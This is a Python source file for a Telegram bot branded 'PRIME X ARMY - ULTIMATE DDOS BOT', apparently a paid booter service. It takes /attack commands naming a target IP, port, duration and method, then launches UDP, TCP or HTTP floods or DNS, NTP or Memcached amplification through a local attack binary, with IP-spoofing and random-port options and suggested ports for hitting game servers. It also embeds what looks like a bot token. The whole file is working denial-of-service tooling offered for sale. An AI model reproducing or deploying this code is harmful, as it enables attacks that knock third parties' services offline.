#!/usr/bin/env python3
"""
🔥 PRIME X ARMY - ULTIMATE DDOS BOT 🔥
Supports: UDP, TCP, HTTP, DNS, NTP, Memcached
Features: Spoofing, Random Ports, Random Delay
"""

import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
import subprocess
import os
import time
import threading
import json
import re
from datetime import datetime

# ==================== CONFIG ====================
BOT_TOKEN = "8421044818:AAEMG_NdBpGsy7aQgMdu8BoGCjfp0B5guY0"
ADMIN_ID = ["8055262553"]
OWNER_USERNAME = "@PRIME_X_ARMY"

# Files
USER_FILE = "primex_users.json"
LOG_FILE = "attack_logs.txt"

# Attack settings
MAX_DURATION = 180
MIN_DURATION = 10
COOLDOWN_TIME = 25
DEFAULT_THREADS = 1500

# Attack methods
ATTACK_METHODS = {
    "udp": {"name": "UDP Flood", "cmd": "./attack", "args": "udp", "best": "Gaming, VPN, DNS"},
    "tcp": {"name": "TCP Flood", "cmd": "./attack", "args": "tcp", "best": "Web, SSH, FTP"},
    "http": {"name": "HTTP Flood", "cmd": "./attack", "args": "http", "best": "Websites, APIs"},
    "dns": {"name": "DNS Amplification", "cmd": "./attack", "args": "dns", "best": "DNS Servers"},
    "ntp": {"name": "NTP Amplification", "cmd": "./attack", "args": "ntp", "best": "NTP Servers"},
    "memcached": {"name": "Memcached Attack", "cmd": "./attack", "args": "memcached", "best": "Memcached Servers"},
}

# Attack options
ATTACK_OPTIONS = {
    "spoof": "--spoof",
    "random_ports": "--random-ports",
    "random_delay": "--random-delay",
}

# BGMI optimized ports
BGMI_PORTS = [443, 8080, 14000, 27015, 27016, 27017, 27018, 27019, 27020]

# ==================== DATA STORAGE ====================
def load_data():
    try:
        with open(USER_FILE, 'r') as f:
            return json.load(f)
    except:
        return {"users": [ADMIN_ID[0]], "stats": {}, "cooldown": {}}

def save_data(data):
    with open(USER_FILE, 'w') as f:
        json.dump(data, f, indent=2)

data = load_data()
users = data.get("users", [ADMIN_ID[0]])
stats = data.get("stats", {})
cooldown_data = data.get("cooldown", {})

# ==================== BOT INIT ====================
bot = telebot.TeleBot(BOT_TOKEN)

# ==================== HELPER FUNCTIONS ====================
def is_admin(user_id):
    return str(user_id) in ADMIN_ID or str(user_id) in users

def update_stats(user_id, method, duration):
    uid = str(user_id)
    if uid not in stats:
        stats[uid] = {"total": 0, "today": 0, "last_reset": datetime.now().strftime("%Y-%m-%d")}
    
    if stats[uid]["last_reset"] != datetime.now().strftime("%Y-%m-%d"):
        stats[uid]["today"] = 0
        stats[uid]["last_reset"] = datetime.now().strftime("%Y-%m-%d")
    
    stats[uid]["total"] += 1
    stats[uid]["today"] += 1
    
    data["stats"] = stats
    save_data(data)

def log_attack(user_id, target, port, duration, method, options):
    with open(LOG_FILE, "a") as f:
        f.write(f"{datetime.now()} | {user_id} | {target}:{port} | {duration}s | {method} | Options: {options}\n")

def check_cooldown(user_id):
    uid = str(user_id)
    if uid in cooldown_data:
        last = cooldown_data[uid]
        remaining = COOLDOWN_TIME - (time.time() - last)
        if remaining > 0:
            return int(remaining)
    return 0

def set_cooldown(user_id):
    cooldown_data[str(user_id)] = time.time()
    data["cooldown"] = cooldown_data
    save_data(data)

def validate_ip(ip):
    pattern = re.compile(r'^(\d{1,3}\.){3}\d{1,3}$')
    if pattern.match(ip):
        parts = ip.split('.')
        for part in parts:
            if int(part) > 255:
                return False
        return True
    return False

# ==================== KEYBOARDS ====================
def main_menu(user_id):
    markup = InlineKeyboardMarkup(row_width=2)
    buttons = [
        InlineKeyboardButton("🚀 UDP FLOOD", callback_data="method_udp"),
        InlineKeyboardButton("🌐 TCP FLOOD", callback_data="method_tcp"),
        InlineKeyboardButton("💻 HTTP FLOOD", callback_data="method_http"),
        InlineKeyboardButton("📡 DNS AMP", callback_data="method_dns"),
        InlineKeyboardButton("⏰ NTP AMP", callback_data="method_ntp"),
        InlineKeyboardButton("💾 MEMCACHED", callback_data="method_memcached"),
        InlineKeyboardButton("🎯 BGMI PORTS", callback_data="bgmi_ports"),
        InlineKeyboardButton("📊 MY STATS", callback_data="stats"),
        InlineKeyboardButton("👤 PROFILE", callback_data="profile"),
        InlineKeyboardButton("⚙️ ATTACK OPTIONS", callback_data="attack_options"),
        InlineKeyboardButton("❓ HELP", callback_data="help")
    ]
    
    if str(user_id) in ADMIN_ID:
        buttons.append(InlineKeyboardButton("🔐 ADMIN", callback_data="admin"))
    
    markup.add(*buttons)
    return markup

def attack_options_menu():
    markup = InlineKeyboardMarkup(row_width=2)
    buttons = [
        InlineKeyboardButton("🕵️ IP SPOOFING", callback_data="opt_spoof"),
        InlineKeyboardButton("🎲 RANDOM PORTS", callback_data="opt_random_ports"),
        InlineKeyboardButton("⏱️ RANDOM DELAY", callback_data="opt_random_delay"),
        InlineKeyboardButton("🔙 BACK", callback_data="menu")
    ]
    markup.add(*buttons)
    return markup

def admin_menu():
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton("👥 ALL USERS", callback_data="admin_users"),
        InlineKeyboardButton("➕ ADD USER", callback_data="admin_add"),
        InlineKeyboardButton("❌ REMOVE USER", callback_data="admin_remove"),
        InlineKeyboardButton("📊 STATS", callback_data="admin_stats"),
        InlineKeyboardButton("📢 BROADCAST", callback_data="admin_broadcast"),
        InlineKeyboardButton("📋 ATTACK LOGS", callback_data="admin_logs"),
        InlineKeyboardButton("🔙 BACK", callback_data="menu")
    )
    return markup

# Store user attack options
user_options = {}

# ==================== COMMAND HANDLERS ====================
@bot.message_handler(commands=['start'])
def start_cmd(message):
    user_id = message.from_user.id
    username = message.from_user.first_name
    
    welcome = f"""
╔════════════════════════════════════════════════════════════╗
║     🔥 PRIME X ARMY - ULTIMATE DDOS BOT 🔥                ║
║                    @PRIME_X_ARMY                          ║
╠════════════════════════════════════════════════════════════╣
║  👤 Welcome, {username}!                                   
║  ⚡ Status: {'✅ PREMIUM' if is_admin(user_id) else '✅ USER'}
║  🛡️ Methods: UDP | TCP | HTTP | DNS | NTP | Memcached    
║  🎯 Features: Spoofing | Random Ports | Random Delay     
║  ⏱️ Max Duration: {MAX_DURATION}s                         
║  🔧 Cooldown: {COOLDOWN_TIME}s                           
╠════════════════════════════════════════════════════════════╣
║  Use buttons below to attack!                             ║
╚════════════════════════════════════════════════════════════╝
"""
    bot.reply_to(message, welcome, parse_mode="Markdown", reply_markup=main_menu(user_id))

@bot.message_handler(commands=['attack'])
def attack_cmd(message):
    user_id = message.from_user.id
    
    if not is_admin(user_id):
        bot.reply_to(message, "❌ You are not authorized! Contact @PRIME_X_ARMY")
        return
    
    args = message.text.split()
    if len(args) < 5:
        bot.reply_to(message, 
            "⚡ USAGE:\n"
            "/attack <IP> <PORT> <TIME> <METHOD> [OPTIONS]\n\n"
            "METHODS:\n"
            "udp, tcp, http, dns, ntp, memcached\n\n"
            "OPTIONS:\n"
            "--spoof (IP spoofing)\n"
            "--random-ports (random ports)\n"
            "--random-delay (random delay)\n\n"
            "Examples:\n"
            "/attack 1.1.1.1 443 60 udp --spoof\n"
            "/attack 1.1.1.1 53 30 dns --spoof --random-ports")
        return
    
    target = args[1]
    port = args[2]
    duration = args[3]
    method = args[4].lower()
    
    # Parse options
    options = []
    for arg in args[5:]:
        if arg.startswith("--"):
            options.append(arg[2:])
    
    # Validate
    if not validate_ip(target):
        bot.reply_to(message, "❌ Invalid IP address!")
        return
    
    try:
        port = int(port)
        duration = int(duration)
        if duration < MIN_DURATION or duration > MAX_DURATION:
            bot.reply_to(message, f"❌ Duration must be {MIN_DURATION}-{MAX_DURATION} seconds!")
            return
        if method not in ATTACK_METHODS:
            bot.reply_to(message, f"❌ Invalid method! Use: {', '.join(ATTACK_METHODS.keys())}")
            return
    except:
        bot.reply_to(message, "❌ Invalid port or duration!")
        return
    
    cooldown = check_cooldown(user_id)
    if cooldown > 0:
        bot.reply_to(message, f"⏳ Wait {cooldown} seconds before next attack!")
        return
    
    set_cooldown(user_id)
    update_stats(user_id, method, duration)
    log_attack(user_id, target, port, duration, method, options)
    
    # Build command
    cmd = f"{ATTACK_METHODS[method]['cmd']} {target} {port} {duration} {DEFAULT_THREADS} {ATTACK_METHODS[method]['args']}"
    for opt in options:
        if opt in ATTACK_OPTIONS:
            cmd += f" {ATTACK_OPTIONS[opt]}"
    
    msg = bot.reply_to(message, 
        f"🔥 ATTACK LAUNCHED!\n\n"
        f"🎯 Target: {target}:{port}\n"
        f"⚡ Method: {ATTACK_METHODS[method]['name']}\n"
        f"⏱️ Duration: {duration}s\n"
        f"🔧 Threads: {DEFAULT_THREADS}\n"
        f"🛡️ Options: {', '.join(options) if options else 'None'}\n\n"
        f"💥 Attack in progress...")
    
    def run_attack():
        subprocess.run(cmd, shell=True)
        bot.edit_message_text(
            f"✅ ATTACK COMPLETE!\n\n"
            f"🎯 Target: {target}:{port}\n"
            f"⏱️ Duration: {duration}s\n"
            f"📊 Check /stats for your usage",
            message.chat.id, msg.message_id)
    
    threading.Thread(target=run_attack).start()

@bot.message_handler(commands=['stats'])
def stats_cmd(message):
    user_id = str(message.from_user.id)
    user_stats = stats.get(user_id, {"total": 0, "today": 0})
    
    msg = f"""
📊 YOUR ATTACK STATS

╔════════════════════════════╗
║  Total Attacks: {user_stats['total']}    
║  Today: {user_stats['today']}         
║  Cooldown: {COOLDOWN_TIME}s      
╚════════════════════════════╝
"""
    bot.reply_to(message, msg)

@bot.message_handler(commands=['methods'])
def methods_cmd(message):
    methods_text = """
⚡ AVAILABLE ATTACK METHODS

🔴 UDP FLOOD - Gaming, VPN, DNS
🔵 TCP FLOOD - Web servers, SSH
🟢 HTTP FLOOD - Websites, APIs
📡 DNS AMPLIFICATION - DNS servers
⏰ NTP AMPLIFICATION - NTP servers
💾 MEMCACHED - Memcached servers

🛡️ OPTIONS:
--spoof (IP spoofing)
--random-ports (random ports)
--random-delay (random delay)

Usage: /attack IP PORT TIME METHOD [OPTIONS]
"""
    bot.reply_to(message, methods_text)

# ==================== CALLBACK HANDLERS ====================
@bot.callback_query_handler(func=lambda call: True)
def handle_callback(call):
    user_id = call.from_user.id
    data = call.data
    
    if data.startswith("method_"):
        method = data.replace("method_", "")
        bot.send_message(call.message.chat.id, 
            f"⚡ Selected: {ATTACK_METHODS.get(method, ATTACK_METHODS['udp'])['name']}\n\n"
            f"Send: /attack IP PORT TIME {method} [OPTIONS]\n\n"
            f"Example: `/attack 1.1.1.1 443 60 {method} --spoof`\n\n"
            f"Add --spoof for IP spoofing\n"
            f"Add --random-ports for random ports\n"
            f"Add --random-delay for random delay",
            parse_mode="Markdown")
        bot.answer_callback_query(call.id)
    
    elif data == "bgmi_ports":
        ports = "\n".join([f"🔹 {p}" for p in BGMI_PORTS])
        bot.send_message(call.message.chat.id,
            f"🎯 BEST BGMI PORTS:\n\n{ports}\n\n"
            f"Recommended: 14000, 27015-27020\n"
            f"Usage: /attack IP 14000 60 udp --spoof")
        bot.answer_callback_query(call.id)
    
    elif data == "attack_options":
        bot.edit_message_text("⚙️ ATTACK OPTIONS", 
                              call.message.chat.id, call.message.message_id, 
                              reply_markup=attack_options_menu())
        bot.answer_callback_query(call.id)
    
    elif data.startswith("opt_"):
        opt = data.replace("opt_", "")
        bot.send_message(call.message.chat.id,
            f"✅ Option enabled: {opt}\n\n"
            f"Use this in your attack: --{opt}\n\n"
            f"Example: /attack 1.1.1.1 443 60 udp --{opt}")
        bot.answer_callback_query(call.id)
    
    elif data == "stats":
        uid = str(user_id)
        user_stats = stats.get(uid, {"total": 0, "today": 0})
        bot.edit_message_text(
            f"📊 STATS\n\nTotal: {user_stats['total']}\nToday: {user_stats['today']}",
            call.message.chat.id, call.message.message_id, reply_markup=main_menu(user_id))
        bot.answer_callback_query(call.id)
    
    elif data == "profile":
        uid = str(user_id)
        role = "ADMIN" if uid in ADMIN_ID else "USER"
        user_stats = stats.get(uid, {"total": 0, "today": 0})
        bot.edit_message_text(
            f"👤 PROFILE\n\n"
            f"ID: {user_id}\n"
            f"Role: {role}\n"
            f"Total Attacks: {user_stats['total']}\n"
            f"Today: {user_stats['today']}\n"
            f"Cooldown: {COOLDOWN_TIME}s",
            call.message.chat.id, call.message.message_id, reply_markup=main_menu(user_id))
        bot.answer_callback_query(call.id)
    
    elif data == "help":
        help_text = """
🔥 PRIME X ARMY BOT HELP

COMMANDS:
/start - Start bot
/attack IP PORT TIME METHOD [OPTIONS] - Launch attack
/methods - Show all methods
/stats - Your stats
/profile - Your profile

METHODS:
udp, tcp, http, dns, ntp, memcached

OPTIONS:
--spoof (IP spoofing)
--random-ports (random ports)
--random-delay (random delay)

BGMI PORTS:
14000, 27015-27020, 443, 8080

Buy Access: @PRIME_X_ARMY
"""
        bot.edit_message_text(help_text, call.message.chat.id, call.message.message_id, reply_markup=main_menu(user_id))
        bot.answer_callback_query(call.id)
    
    elif data == "admin" and str(user_id) in ADMIN_ID:
        bot.edit_message_text("🔐 ADMIN PANEL", call.message.chat.id, call.message.message_id, reply_markup=admin_menu())
        bot.answer_callback_query(call.id)
    
    elif data == "admin_logs" and str(user_id) in ADMIN_ID:
        if os.path.exists(LOG_FILE):
            with open(LOG_FILE, "r") as f:
                logs = f.read()[-3000:]
                bot.send_message(call.message.chat.id, f"📋 ATTACK LOGS:\n\n{logs}")
        else:
            bot.send_message(call.message.chat.id, "No logs found!")
        bot.answer_callback_query(call.id)
    
    elif data == "admin_stats" and str(user_id) in ADMIN_ID:
        total_users = len(users)
        total_attacks = sum(s.get("total", 0) for s in stats.values())
        active_users = sum(1 for s in stats.values() if s.get("today", 0) > 0)
        bot.edit_message_text(
            f"📊 BOT STATISTICS\n\n"
            f"Total Users: {total_users}\n"
            f"Active Today: {active_users}\n"
            f"Total Attacks: {total_attacks}",
            call.message.chat.id, call.message.message_id, reply_markup=admin_menu())
        bot.answer_callback_query(call.id)
    
    elif data == "menu":
        bot.edit_message_text("🔥 PRIME X ARMY", call.message.chat.id, call.message.message_id, reply_markup=main_menu(user_id))
        bot.answer_callback_query(call.id)

# ==================== ADMIN COMMANDS ====================
@bot.message_handler(commands=['add'])
def add_user_cmd(message):
    if str(message.from_user.id) not in ADMIN_ID:
        bot.reply_to(message, "❌ Admin only!")
        return
    
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /add USER_ID")
        return
    
    new_user = args[1]
    if new_user not in users:
        users.append(new_user)
        data["users"] = users
        save_data(data)
        bot.reply_to(message, f"✅ User {new_user} added!")
    else:
        bot.reply_to(message, "User already exists!")

@bot.message_handler(commands=['remove'])
def remove_user_cmd(message):
    if str(message.from_user.id) not in ADMIN_ID:
        bot.reply_to(message, "❌ Admin only!")
        return
    
    args = message.text.split()
    if len(args) != 2:
        bot.reply_to(message, "Usage: /remove USER_ID")
        return
    
    rem_user = args[1]
    if rem_user in users and rem_user not in ADMIN_ID:
        users.remove(rem_user)
        data["users"] = users
        save_data(data)
        bot.reply_to(message, f"✅ User {rem_user} removed!")
    else:
        bot.reply_to(message, "User not found or cannot remove admin!")

@bot.message_handler(commands=['allusers'])
def all_users_cmd(message):
    if str(message.from_user.id) not in ADMIN_ID:
        bot.reply_to(message, "❌ Admin only!")
        return
    
    user_list = "\n".join([f"👤 {u}" for u in users])
    bot.reply_to(message, f"📋 AUTHORIZED USERS:\n\n{user_list}\n\nTotal: {len(users)}")

@bot.message_handler(commands=['broadcast'])
def broadcast_cmd(message):
    if str(message.from_user.id) not in ADMIN_ID:
        bot.reply_to(message, "❌ Admin only!")
        return
    
    args = message.text.split(maxsplit=1)
    if len(args) != 2:
        bot.reply_to(message, "Usage: /broadcast MESSAGE")
        return
    
    msg_text = args[1]
    sent = 0
    for uid in users:
        try:
            bot.send_message(uid, f"📢 BROADCAST:\n\n{msg_text}")
            sent += 1
        except:
            pass
    
    bot.reply_to(message, f"✅ Broadcast sent to {sent} users!")

# ==================== MAIN ====================
def check_binary():
    if not os.path.exists("./attack"):
        print("⚠️ attack binary not found!")
        print("Run: gcc -o attack attack.c -lpthread -O3")
        return False
    return True

if __name__ == "__main__":
    print("""
╔════════════════════════════════════════════════════════════╗
║     🔥 PRIME X ARMY - ULTIMATE DDOS BOT 🔥                ║
║                     @PRIME_X_ARMY                         ║
╠════════════════════════════════════════════════════════════╣
║  ✅ Bot Online                                            ║
║  ✅ Admin: 8055262553                                     ║
║  ✅ Methods: UDP | TCP | HTTP | DNS | NTP | Memcached    ║
║  ✅ Features: Spoofing | Random Ports | Random Delay     ║
║  ✅ Status: READY                                         ║
╚════════════════════════════════════════════════════════════╝
    """)
    
    if not check_binary():
        print("\n⚠️ Please compile attack.c first!")
        print("   gcc -o attack attack.c -lpthread -O3\n")
    else:
        print("✅ Attack binary found!\n")
    
    bot.infinity_polling()